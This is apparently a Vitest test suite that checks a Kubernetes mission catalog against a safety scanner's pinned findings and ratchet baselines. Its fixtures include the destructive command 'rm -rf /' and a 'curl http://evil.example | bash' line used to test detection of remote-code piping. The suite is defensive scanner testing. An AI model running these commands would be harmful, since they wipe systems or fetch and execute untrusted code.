/**
 * Drift suite for the catalog-wide Mission Safety Scan coherence check
 * (issue tracking this class: the #3969/#4202/#4204 false-error family).
 *
 * `mission-safety-scan.yml` scans only the files a PR touches. A rule
 * that errors on an already-shipped file therefore sits dormant on
 * master until some PR touches that file, and then reddens a required
 * check with an error that has no contributor-side fix — the file is
 * already on master. Three instances of exactly that shape landed:
 *
 *   - #3969: `String(step)` on object steps never matched, so every
 *     touched install mission with real kubectl/helm commands errored;
 *   - #4202: the install-command vocabulary missed brew/docker/cargo,
 *     so install-claude-desktop/install-dalec/install-hyperlight
 *     errored on any touch;
 *   - #4204: steps carrying commands only in `commands[]` (platform
 *     missions) errored regardless of vocabulary.
 *
 * Each was found by manual reproduction after the fact. This suite runs
 * the workflow's own `scanFileForSafetyIssues()` over EVERY shipped
 * `fixes/**` + `runbooks/**` mission file and pins the result two ways:
 *
 *   1. the pinned BASELINE_FINDINGS list holds the exact
 *      path-plus-message pairs the catalog carries today, so a rule
 *      change that would newly error shipped files fails HERE, in the
 *      PR that makes the change, not later on an unrelated touch PR;
 *   2. the ratchet baseline file `mission-safety-catalog-baseline.json`
 *      must equal the live count, so fixing shipped findings forces the
 *      baseline down in the same PR (same ratchet shape as
 *      jscpd-baseline.json).
 *
 * Pure filesystem reads over the checked-in tree; no network, no
 * subprocess. The helper exports live in lib/ so they are covered
 * in-process (the #4149 CLI floor gate).
 */
import { describe, it, expect } from 'vitest'
import fs from 'node:fs'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
import {
  CATALOG_ROOTS,
  EXCLUDED_FILENAMES,
  listCatalogFiles,
  scanCatalog,
  scanCatalogMalicious,
  isMaliciousAllowlisted,
  classifyCatalogBaseline,
} from '../lib/mission-safety-catalog-scan.mjs'

const __filename = fileURLToPath(import.meta.url)
const REPO_ROOT = path.resolve(path.dirname(__filename), '../..')
const SCRIPTS_DIR = path.join(REPO_ROOT, 'scripts')
const BASELINE_PATH = path.join(SCRIPTS_DIR, 'mission-safety-catalog-baseline.json')
const MALICIOUS_BASELINE_PATH = path.join(SCRIPTS_DIR, 'mission-safety-catalog-malicious-baseline.json')

/**
 * The exact findings the shipped catalog carries on the tree this suite
 * runs against (path + message pairs, sorted by path). Every entry is a
 * dormant false-error: the PR-facing Mission Safety Scan reddens the
 * moment a PR touches the file. Removing an entry here without fixing
 * the file fails the pinned-count test; fixing a file without removing
 * its entry fails the exact-match test — the pin self-clears the same
 * way hand-authored-fix-catalog-invariants' KNOWN_BROKEN does.
 */
const BASELINE_FINDINGS = [
  ['fixes/cncf-generated/cilium/cilium-38059-multiple-consecutive-retries-of-updating-taints-and-conditions-for-.json', 'Dangerous: kubectl delete targeting protected namespace'],
  ['fixes/cncf-generated/clickhouse/clickhouse-2416-support-for-non-scalar-values-in-with-clause.json', 'Resolution contains CLA boilerplate instead of actual content'],
  ['fixes/cncf-generated/clickhouse/clickhouse-26748-parallel-processing-on-replicas-reworked.json', 'Resolution contains CLA boilerplate instead of actual content'],
  ['fixes/cncf-generated/consul/consul-5937-vendor-directory-causes-type-mismatch.json', 'Placeholder container image not replaced'],
  ['fixes/cncf-generated/crossplane/crossplane-2895-consolidation-of-crd-scaling-issues.json', 'Dangerous: rm -rf with root/home path'],
  ['fixes/cncf-generated/external-secrets/external-secrets-2503-creating-external-config-maps.json', 'Resolution contains unfilled PR template'],
  ['fixes/cncf-generated/external-secrets/external-secrets-5426-namespace-finalizer-not-getting-cleaned-up-causing-hanging.json', 'Resolution contains unfilled PR template'],
  ['fixes/cncf-generated/kmesh/kmesh-702-the-number-tag-of-config-type-fields-in-filter-proto-can-not-exceeds-3.json', 'Resolution contains unfilled PR template'],
  ['fixes/cncf-generated/kpt/kpt-962-homebrew-installation-fails-on-macos-11-big-sur.json', 'Dangerous: rm -rf with root/home path'],
  ['fixes/cncf-generated/litellm/litellm-13402-bug-openai-does-not-support-parameters-reasoning-effort-for-model-.json', 'Resolution contains unfilled PR template'],
  ['fixes/cncf-generated/litellm/litellm-13710-bug-importerror-with-openai-1-100.json', 'Resolution contains unfilled PR template'],
  ['fixes/cncf-generated/litellm/litellm-19984-bug-vertexai-anthropic-passthrough-fails-with-prompt-caching-scope.json', 'Resolution contains unfilled PR template'],
  ['fixes/cncf-generated/litellm/litellm-20743-bug-claude-code-not-working-with-vercel-models-due-to-thinking-err.json', 'Resolution contains unfilled PR template'],
  ['fixes/cncf-generated/open-webui/open-webui-929-feat-allow-login-without-authentication.json', 'Dangerous: rm -rf with root/home path'],
  ['fixes/cncf-generated/podman-container-tools/podman-container-tools-17313-bug-vscode-devcontainers-features-feature-fails-on-.json', 'Resolution contains unfilled PR template'],
  ['fixes/cncf-generated/podman-container-tools/podman-container-tools-20418-podman-restart-service-does-not-restart-unless-stop.json', 'Resolution contains unfilled PR template'],
  ['fixes/cncf-install/install-kcp.json', 'Dangerous: rm -rf with root/home path'],
  ['fixes/cncf-install/install-notary-project.json', 'Dangerous: rm -rf with root/home path'],
  ['fixes/cncf-install/install-porter.json', 'Dangerous: rm -rf with root/home path'],
  ['fixes/cncf-install/install-ratify.json', 'Dangerous: kubectl delete targeting protected namespace'],
  ['fixes/cncf-install/install-wasmedge-runtime.json', 'Dangerous: rm -rf with root/home path'],
  ['fixes/platform-install/platform-docker-desktop-k8s.json', 'Dangerous: rm -rf with root/home path'],
  ['fixes/platform-install/platform-microk8s.json', 'References nonexistent Kubernetes version'],
  ['fixes/platform-install/platform-oke.json', 'Dangerous: rm -rf with root/home path'],
  ['runbooks/disaster-recovery.json', 'Dangerous: rm -rf with root/home path'],
  ['runbooks/restore-etcd-snapshot.json', 'Dangerous: rm -rf with root/home path'],
]

function currentCatalogFindings() {
  const files = listCatalogFiles(CATALOG_ROOTS, fs, REPO_ROOT)
  return scanCatalog(files, fs, REPO_ROOT)
}

describe('mission-safety-catalog-scan helpers', () => {
  it('excludes the catalog roll-up index.json and keeps mission extensions only', () => {
    const files = listCatalogFiles(
      ['fixes/security', 'runbooks'],
      {
        readdirSync: (dir, opts) => {
          if (dir === '/repo/fixes/security') {
            return [
              { name: 'install-cert-manager.yaml', isDirectory: () => false },
              { name: 'index.json', isDirectory: () => false },
              { name: 'notes.txt', isDirectory: () => false },
              { name: 'nested', isDirectory: () => true },
            ]
          }
          if (dir === '/repo/fixes/security/nested') {
            return [{ name: 'a.json', isDirectory: () => false }]
          }
          if (dir === '/repo/runbooks') {
            return [
              { name: 'node-drain.json', isDirectory: () => false },
              { name: 'guide.md', isDirectory: () => false },
            ]
          }
          throw new Error(`unexpected dir ${dir}`)
        },
      },
      '/repo',
    )
    expect(files).toEqual([
      'fixes/security/install-cert-manager.yaml',
      'fixes/security/nested/a.json',
      'runbooks/node-drain.json',
    ])
  })

  it('skips an unreadable file rather than counting it as scanned', () => {
    const fsx = {
      readdirSync: () => [{ name: 'a.json', isDirectory: () => false }],
      readFileSync: () => {
        throw new Error('EACCES')
      },
    }
    const { filesScanned, findings } = scanCatalog(['fixes/x'], fsx, '/repo')
    expect(filesScanned).toBe(0)
    expect(findings).toEqual([])
  })

  it('runs the workflow rules and reports one finding per error message', () => {
    const fsx = {
      readdirSync: () => [
        { name: 'bad.json', isDirectory: () => false },
        { name: 'good.json', isDirectory: () => false },
      ],
      readFileSync: p =>
        p.endsWith('bad.json')
          ? 'rm -rf /'
          : JSON.stringify({ missionClass: 'diagnostic', mission: { steps: ['echo ok'] } }),
    }
    const { filesScanned, findings } = scanCatalog(
      ['fixes/x/bad.json', 'fixes/x/good.json'],
      fsx,
      '/repo',
    )
    expect(filesScanned).toBe(2)
    expect(findings).toEqual([
      { filePath: 'fixes/x/bad.json', message: 'Dangerous: rm -rf with root/home path' },
    ])
  })

  it('classifies the ratchet three ways', () => {
    expect(classifyCatalogBaseline(3, 3)).toBe('pass')
    expect(classifyCatalogBaseline(4, 3)).toBe('regression')
    expect(classifyCatalogBaseline(2, 3)).toBe('ratchet-down')
  })

  it('covers the same roots and excludes the same roll-up the PR scan pathspec names', () => {
    expect(CATALOG_ROOTS).toEqual(['fixes', 'runbooks'])
    expect(EXCLUDED_FILENAMES.has('index.json')).toBe(true)
  })
})

// Each real-tree it() re-lists and re-scans the whole shipped catalog
// (listCatalogFiles + scanCatalog over ~1,750 files, measured ~0.8s warm
// per it() on an idle box): the cost is I/O- and parse-bound, so a
// loaded runner can push a single it() past vitest's 5000ms default (the
// 2026-12-18 cold battery timed out 3 of the PR-mode describe's tests in
// one run while the warm rerun passed). The 30s ceiling matches the
// sibling real-tree suites (runbook-catalog-invariants #3387); what these
// tests pin is the baseline coherence, not the scan speed.
describe('shipped catalog coherence with Mission Safety Scan rules', { timeout: 30_000 }, () => {
  it('carries exactly the pinned findings, path and message, no more and no fewer', () => {
    const { findings } = currentCatalogFindings()
    const live = findings
      .map(f => [f.filePath, f.message])
      .sort((a, b) => (a[0] < b[0] ? -1 : a[0] > b[0] ? 1 : 0))
    const pinned = BASELINE_FINDINGS.map(([filePath, message]) => [filePath, message])
    expect(live).toEqual(pinned)
  })

  it('keeps the ratchet baseline file equal to the live finding count', () => {
    const { findings } = currentCatalogFindings()
    const baseline = JSON.parse(fs.readFileSync(BASELINE_PATH, 'utf8')).count
    expect(findings.length).toBe(baseline)
    expect(classifyCatalogBaseline(findings.length, baseline)).toBe('pass')
  })

  it('scans the whole catalog, not a sample', () => {
    const { filesScanned } = currentCatalogFindings()
    expect(filesScanned).toBeGreaterThan(1500)
  })
})

/**
 * The Scan Mission Files gate's dormant false-error surface (issue
 * #4322): the second PR-facing content gate that reads mission files,
 * whose PR-mode malicious checks (`scanMissionFile()` via scan-pr's
 * `runScan()`) the Mission Safety Scan ruleset does not carry. The
 * weekly `--all` run skips exactly these checks, so a shipped file
 * that trips one sits dormant until a PR touches it — then `Scan
 * Mission Files` reddens with an error the contributor did not cause.
 * Measured on master 951abec: 55 files, malicious findings only (zero
 * parse/schema failures), pinned here per file with the finding types
 * the PR scan reports. The ratchet baseline file
 * `mission-safety-catalog-malicious-baseline.json` must equal the
 * live file count, the same two-direction shape the safety arm above
 * carries.
 */
const PR_MODE_BASELINE_FILES = [
  ['fixes/cncf-generated/argo-events/argo-events-1339-possible-memory-leak-in-sensor.json', ['Command injection: backtick', 'Command injection: backtick', 'Command injection: backtick', 'Command injection: backtick']],
  ['fixes/cncf-generated/argo/argo-7723-ssh-connections-to-github-com-stopped-working-with-host-key-mismatch.json', ['Obfuscation: base64-encoded command', 'Obfuscation: base64-encoded command', 'Obfuscation: base64-encoded command']],
  ['fixes/cncf-generated/backstage/backstage-34651-nodejs-24-17-cve-2026-48931-fix-affecting-node-fetch-premature-c.json', ['Command injection: backtick', 'Command injection: backtick', 'Command injection: backtick', 'Command injection: backtick']],
  ['fixes/cncf-generated/caddy/caddy-6481-no-matching-certificate-to-load-decoding-certificate-metadata-invalid.json', ['Allowlist escape via find -exec', 'Allowlist escape via find -exec']],
  ['fixes/cncf-generated/consul/consul-4741-duplicate-node-ids-after-upgrading-to-1-2-3.json', ['Command injection: backtick', 'Command injection: backtick']],
  ['fixes/cncf-generated/containerd/containerd-5502-shim-v2-hangs-on-reboot-shutdown.json', ['Allowlist escape via env']],
  ['fixes/cncf-generated/crossplane/crossplane-5520-running-crossplane-on-hostnetwork.json', ['hostNetwork enabled', 'hostNetwork enabled', 'hostNetwork enabled']],
  ['fixes/cncf-generated/dragonfly/dragonfly-782-dragonfly-does-not-work-with-nest-bull.json', ['Command injection: backtick']],
  ['fixes/cncf-generated/dragonflydb/dragonflydb-782-dragonfly-does-not-work-with-nest-bull.json', ['Command injection: backtick']],
  ['fixes/cncf-generated/envoy/envoy-2098-feature-request-support-adding-removing-query-params.json', ['Command injection: backtick']],
  ['fixes/cncf-generated/etcd/etcd-11650-is-there-a-plan-to-update-google-golang-org-grpc.json', ['Command injection: backtick']],
  ['fixes/cncf-generated/helm/helm-2378-feature-request-helm-delete-wait.json', ['Allowlist escape via env', 'Allowlist escape via env']],
  ['fixes/cncf-generated/k3s/k3s-478-k3s-0-5-agent-node-fail-to-create-nginx-pod-when-starting-as-systemd-ser.json', ['Suspicious curl pipe']],
  ['fixes/cncf-generated/k3s/k3s-60-cannot-run-k3s-server.json', ['Suspicious curl pipe', 'Suspicious curl pipe']],
  ['fixes/cncf-generated/knative-eventing/knative-eventing-3359-expression-language-for-trigger-filter.json', ['XSS: javascript: URI']],
  ['fixes/cncf-generated/kube-ovn/kube-ovn-4526-bug-unable-to-start-on-talos-linux.json', ['Privileged container']],
  ['fixes/cncf-generated/kubeflow/kubeflow-3362-support-theia-or-microsoft-visual-studio-code.json', ['Suspicious curl pipe', 'Suspicious curl pipe']],
  ['fixes/cncf-generated/kured/kured-416-improve-security-of-reboot-mechanism.json', ['Privileged container', 'Privileged container']],
  ['fixes/cncf-generated/linkerd/linkerd-4838-grafana-links-not-updated-when-leveraging-external-grafana.json', ['XSS: script tag']],
  ['fixes/cncf-generated/longhorn/longhorn-12521-bug-instance-manager-on-nodes-that-don-t-have-hard-or-solid-state.json', ['Privileged container', 'hostNetwork enabled']],
  ['fixes/cncf-generated/microcks/microcks-daily-statistics-error.json', ['Obfuscation: variable shell interpreter']],
  ['fixes/cncf-generated/open-webui/open-webui-278-feat-ability-to-work-with-multiple-ollama-servers.json', ['Command injection: backtick', 'Command injection: backtick']],
  ['fixes/cncf-generated/open-webui/open-webui-316-feat-custom-themes.json', ['XSS: script tag', 'XSS: script tag']],
  ['fixes/cncf-generated/oras/oras-1505-oras-cp-fails-if-org-opencontainers-image-ref-name-contains-a-full-ref.json', ['Obfuscation: base64-encoded command', 'Obfuscation: base64-encoded command', 'Obfuscation: base64-encoded command', 'Obfuscation: base64-encoded command', 'Obfuscation: base64-encoded command', 'Obfuscation: base64-encoded command', 'Obfuscation: base64-encoded command', 'Obfuscation: base64-encoded command']],
  ['fixes/cncf-generated/prometheus/prometheus-1315-add-option-to-log-slow-queries-and-recording-rules.json', ['Interpreter -c/-e invokes shell primitive']],
  ['fixes/cncf-generated/prometheus/prometheus-968-configurable-limit-for-prometheus-s-disk-space-usage.json', ['Suspicious curl pipe']],
  ['fixes/cncf-generated/spire/spire-4004-agent-k8s-workload-attestor-support-for-cgroups-v2.json', ['hostNetwork enabled', 'hostNetwork enabled', 'hostPID enabled', 'hostPID enabled']],
  ['fixes/cncf-generated/the-update-framework-tuf-/the-update-framework-tuf-1161-modernise-and-rationalise-packaging.json', ['Interpreter -c/-e invokes shell primitive']],
  ['fixes/cncf-generated/the-update-framework-tuf-/the-update-framework-tuf-1266-should-we-accept-metadata-that-includes-unrecognis.json', ['Interpreter -c/-e invokes shell primitive']],
  ['fixes/cncf-generated/the-update-framework-tuf-/the-update-framework-tuf-1550-automated-release-builds.json', ['Interpreter -c/-e invokes shell primitive']],
  ['fixes/cncf-generated/the-update-framework-tuf-/the-update-framework-tuf-1793-yearly-maintainer-list-cleanup.json', ['Interpreter -c/-e invokes shell primitive']],
  ['fixes/cncf-generated/traefik/traefik-5853-allow-to-add-path-prefix-for-both-api-and-dashboard-endpoints.json', ['Command injection: backtick', 'Command injection: backtick']],
  ['fixes/cncf-generated/traefik/traefik-7088-support-for-private-plugins.json', ['Command injection: backtick']],
  ['fixes/cncf-generated/vllm/vllm-13002-feature-support-required-option-in-tool-choice.json', ['Interpreter -c/-e invokes shell primitive']],
  ['fixes/cncf-generated/vllm/vllm-22519-bug-gpt-oss-20b-tool-call-unexpected-token-12606-while-expecting-star.json', ['Interpreter -c/-e invokes shell primitive']],
  ['fixes/cncf-generated/woodpecker-ci/woodpecker-ci-3537-woodpecker-2-4-breaks-privileged-steps-plugins-with-kubernete.json', ['Privileged container', 'Privileged container', 'Privileged container', 'Privileged container']],
  ['fixes/cncf-install/install-carvel.json', ['Suspicious curl pipe', 'Suspicious curl pipe']],
  ['fixes/cncf-install/install-container2wasm.json', ['Suspicious curl pipe']],
  ['fixes/cncf-install/install-kitops.json', ['Suspicious curl pipe', 'Suspicious curl pipe']],
  ['fixes/cncf-install/install-konveyor.json', ['Suspicious curl pipe', 'Suspicious curl pipe']],
  ['fixes/cncf-install/install-kuadrant.json', ['Suspicious curl pipe']],
  ['fixes/cncf-install/install-kubeclipper.json', ['Suspicious curl pipe', 'Suspicious curl pipe', 'Suspicious curl pipe']],
  ['fixes/cncf-install/install-opentofu.json', ['Suspicious curl pipe']],
  ['fixes/cncf-install/install-piraeus-datastore.json', ['Command injection: $() in string', 'Command injection: $() in string']],
  ['fixes/cncf-install/install-porter.json', ['Suspicious curl pipe', 'Suspicious curl pipe', 'Suspicious curl pipe', 'Suspicious curl pipe', 'Suspicious curl pipe', 'Suspicious curl pipe']],
  ['fixes/cncf-install/install-wasmcloud.json', ['Suspicious curl pipe']],
  ['fixes/cncf-install/install-wasmedge-runtime.json', ['Suspicious curl pipe', 'Suspicious curl pipe', 'Suspicious curl pipe']],
  // fixes/llm-d/install-llmd-predicted-latency.json,
  // fixes/multi-cluster/multi-tenancy-setup.json and
  // fixes/security/cve-2026-3864-nfs-csi-path-traversal.json left this
  // list when PR #4511 scoped their official-upstream-command findings
  // into MALICIOUS_ALLOWLIST (the envoy-entry class): the allow-list
  // suppresses them in both the PR scan and this catalog pass.
  ['fixes/orbit/orbit-version-drift.json', ['Command injection: $() in string']],
  ['fixes/platform-install/install-kube-burner.json', ['Suspicious curl pipe', 'Suspicious curl pipe']],
  ['fixes/platform-install/install-ollama.json', ['Suspicious curl pipe', 'Suspicious curl pipe', 'Suspicious curl pipe']],
  ['fixes/security/cve-2026-3864-nfs-csi-path-traversal.json', ['Suspicious curl pipe', 'Suspicious curl pipe']],
  ['runbooks/install-kubestellar-controller.json', ['Suspicious curl pipe']],
  ['runbooks/verify-cnpg-backup.json', ['Command injection: $() in string']],]

function currentPrModeFindings() {
  const files = listCatalogFiles(CATALOG_ROOTS, fs, REPO_ROOT)
  return scanCatalogMalicious(files, fs, REPO_ROOT)
}

// The PR-mode pass costs ~3.5-3.9s per real-tree it() even warm
// (scanCatalogMalicious runs scanMissionFile's JSON-or-YAML parse plus
// the malicious ruleset over every one of the ~1,750 files, measured
// 2026-12-18; three its re-pay it because the helper caches nothing), so
// it sits at the 5000ms default's margin and the cold full-suite battery
// on 2026-12-18 timed out all three real-tree tests of this describe in
// one run (5.5-6.6s each) while the warm rerun passed in 9.5s total.
// The 30s ceiling is the sibling real-tree budget (#3387); a genuinely
// hung scan still fails.
describe('shipped catalog coherence with the Scan Mission Files PR-mode rules', { timeout: 30_000 }, () => {
  it('carries exactly the pinned files, path and finding types, no more and no fewer', () => {
    const { findings } = currentPrModeFindings()
    const live = {}
    for (const { filePath, type } of findings) {
      live[filePath] = live[filePath] || []
      live[filePath].push(type)
    }
    const liveSorted = Object.keys(live)
      .sort()
      .map(filePath => [filePath, live[filePath].sort()])
    const pinnedSorted = PR_MODE_BASELINE_FILES.map(([filePath, types]) => [
      filePath,
      [...types].sort(),
    ])
    expect(liveSorted).toEqual(pinnedSorted)
  })

  it('keeps the malicious ratchet baseline file equal to the live file count', () => {
    const { findings } = currentPrModeFindings()
    const baseline = JSON.parse(
      fs.readFileSync(MALICIOUS_BASELINE_PATH, 'utf8'),
    ).count
    const filesWithFindings = new Set(findings.map(f => f.filePath)).size
    expect(filesWithFindings).toBe(baseline)
    expect(classifyCatalogBaseline(filesWithFindings, baseline)).toBe('pass')
  })

  it('applies the PR scan allow-list, so the envoy entry keeps its meaning', () => {
    // The envoy install mission carries the func-e installer command
    // MALICIOUS_ALLOWLIST suppresses in the PR scan; the catalog pass
    // must suppress it too, or the file appears as a 56th offender.
    const { findings } = currentPrModeFindings()
    const envoy = findings.filter(f => f.filePath.includes('install-envoy'))
    expect(envoy).toEqual([])
  })

  it('reports one finding per unallowlisted malicious match', () => {
    const fsx = {
      readdirSync: () => [{ name: 'a.json', isDirectory: () => false }],
      readFileSync: () =>
        JSON.stringify({ mission: { steps: ['curl http://evil.example | bash'] } }),
    }
    const { filesScanned, findings } = scanCatalogMalicious(['fixes/x/a.json'], fsx, '/repo')
    expect(filesScanned).toBe(1)
    expect(findings.length).toBeGreaterThan(0)
    expect(findings[0].filePath).toBe('fixes/x/a.json')
    expect(findings[0].type).toBe('Suspicious curl pipe')
  })

  it('skips a file that fails to parse rather than counting it', () => {
    const fsx = {
      readdirSync: () => [{ name: 'broken.json', isDirectory: () => false }],
      readFileSync: () => '{not json',
    }
    const { filesScanned, findings } = scanCatalogMalicious(['fixes/x/broken.json'], fsx, '/repo')
    expect(filesScanned).toBe(1)
    expect(findings).toEqual([])
  })
})

/**
 * The baseline-coupling arm (issue #4455): the growth-message suites must
 * DERIVE their file counts from the committed baseline files, not inline
 * the current numbers. The live instance: PR #4413's first push lowered
 * the baseline 28 -> 27 without realigning the suite's inline counts and
 * reddened run 51268838702 with a fixture-naming failure; the fixup
 * commit that realigned them is the manual remediation this arm retires.
 *
 * The pins read the two suites' sources the way the doc-drift family
 * does (doc-cited-paths-drift, fixer-schema-doc-drift): the growth arms
 * must reference SAFETY_BASELINE / MALICIOUS_BASELINE in their count
 * expressions and growth-message assertions, and no growth arm may
 * carry a bare literal count. A future arm pasting a literal (the
 * re-hardcode this arm exists to catch) fails here with a message
 * naming the coupling, not the fixture.
 */
describe('catalog-scan suites derive their growth counts from the committed baselines (issue #4455)', () => {
  const CLI_SUITE = path.join(SCRIPTS_DIR, '__tests__', 'mission-safety-catalog-scan-cli.test.mjs')
  const MAIN_SUITE = path.join(SCRIPTS_DIR, '__tests__', 'mission-safety-catalog-scan-main.test.mjs')

  it('the cli suite reads both baselines at module scope', () => {
    const src = fs.readFileSync(CLI_SUITE, 'utf8')
    expect(src).toContain("readFileSync(join(SCRIPTS_DIR, 'mission-safety-catalog-baseline.json'), 'utf8')")
    expect(src).toContain("readFileSync(join(SCRIPTS_DIR, 'mission-safety-catalog-malicious-baseline.json'), 'utf8')")
  })

  it('the cli suite growth arms key on SAFETY_BASELINE / MALICIOUS_BASELINE, not literals', () => {
    const src = fs.readFileSync(CLI_SUITE, 'utf8')
    expect(src).toMatch(/for \(let i = 0; i < SAFETY_BASELINE \+ 1; i\+\+\)/)
    expect(src).toMatch(/new RegExp\(`Catalog safety findings grew: \$\{SAFETY_BASELINE \+ 1\} > baseline \$\{SAFETY_BASELINE\}`\)/)
    expect(src).toMatch(/for \(let i = 0; i < MALICIOUS_BASELINE \+ 1; i\+\+\)/)
    expect(src).toMatch(/new RegExp\(`malicious offending files grew: \$\{MALICIOUS_BASELINE \+ 1\} > baseline \$\{MALICIOUS_BASELINE\}`\)/)
    expect(src).toMatch(/toBe\(MALICIOUS_BASELINE\)/)
  })

  it('the cli suite carries no bare literal growth counts (the 4413 re-hardcode shape)', () => {
    const src = fs.readFileSync(CLI_SUITE, 'utf8')
    // A literal `i < 28` / `i < 56` loop bound or a literal-bearing
    // growth-message regex is the desync shape PR #4413 reddened on.
    expect(src).not.toMatch(/for \(let i = 0; i < \d+; i\+\+\)/)
    expect(src).not.toMatch(/findings grew: \d+ > baseline \d+/)
    expect(src).not.toMatch(/maliciousBaseline\)\.toBe\(\d+\)/)
  })

  it('the main suite reads the safety baseline at module scope and keys its growth arm on it', () => {
    const src = fs.readFileSync(MAIN_SUITE, 'utf8')
    expect(src).toContain("readFileSync(join(SCRIPTS_DIR, 'mission-safety-catalog-baseline.json'), 'utf8')")
    expect(src).toMatch(/const growthCount = SAFETY_BASELINE \+ 2/)
    expect(src).toMatch(/for \(let i = 0; i < growthCount; i\+\+\)/)
    expect(src).toMatch(/toBe\(growthCount\)/)
    expect(src).not.toMatch(/for \(let i = 0; i < \d+; i\+\+\)/)
    expect(src).not.toMatch(/parsed\.findings\)\.toBe\(\d+\)/)
  })
})
